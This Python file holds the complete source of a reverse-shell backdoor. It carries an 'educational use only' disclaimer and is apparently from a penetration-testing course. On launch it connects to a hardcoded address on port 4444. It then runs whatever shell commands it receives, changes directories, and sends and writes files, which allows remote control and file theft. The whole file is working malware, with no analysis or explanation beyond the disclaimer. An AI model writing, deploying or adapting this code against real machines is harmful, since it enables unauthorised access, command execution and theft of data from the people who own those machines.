"""
Initial version - Victim backdoor (kept for reference).
⚠️ Educational use only.
"""
import socket
import subprocess
import json
import os
import base64


class Backdoor:
    def __init__(self, ip, port):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.connection.connect((ip, port))

    def safe_send(self, data):
        json_data = json.dumps(data)
        self.connection.send(json_data.encode())

    def safe_receive(self):
        json_data = b""
        while True:
            try:
                json_data = json_data + self.connection.recv(1024)
                return json.loads(json_data)
            except ValueError:
                continue

    def change_path(self, path):
        os.chdir(path)
        return "[+] changing path to " + path

    def read_file(self, path):
        with open(path, "rb") as file:
            return base64.b64encode(file.read())

    def write_file(self, path, content):
        with open(path, "wb") as file:
            file.write(base64.b64decode(content))
            return "[+] Upload was successful"

    def run_system_commands(self, command):
        return subprocess.check_output(command, shell=True)

    def run(self):
        while True:
            command = self.safe_receive()
            try:
                if command[0] == "exit":
                    self.connection.close()
                    exit()
                elif command[0] == "cd" and len(command) > 1:
                    command_result = self.change_path(command[1])
                elif command[0] == "download":
                    command_result = self.read_file(command[1]).decode()
                elif command[0] == "upload":
                    command_result = self.write_file(command[1], command[2])
                else:
                    command_result = self.run_system_commands(command).decode()
            except Exception:
                command_result = "[-] There is an error on the command"

            self.safe_send(command_result)


my_backdoor = Backdoor("192.168.149.129", 4444)
my_backdoor.run()
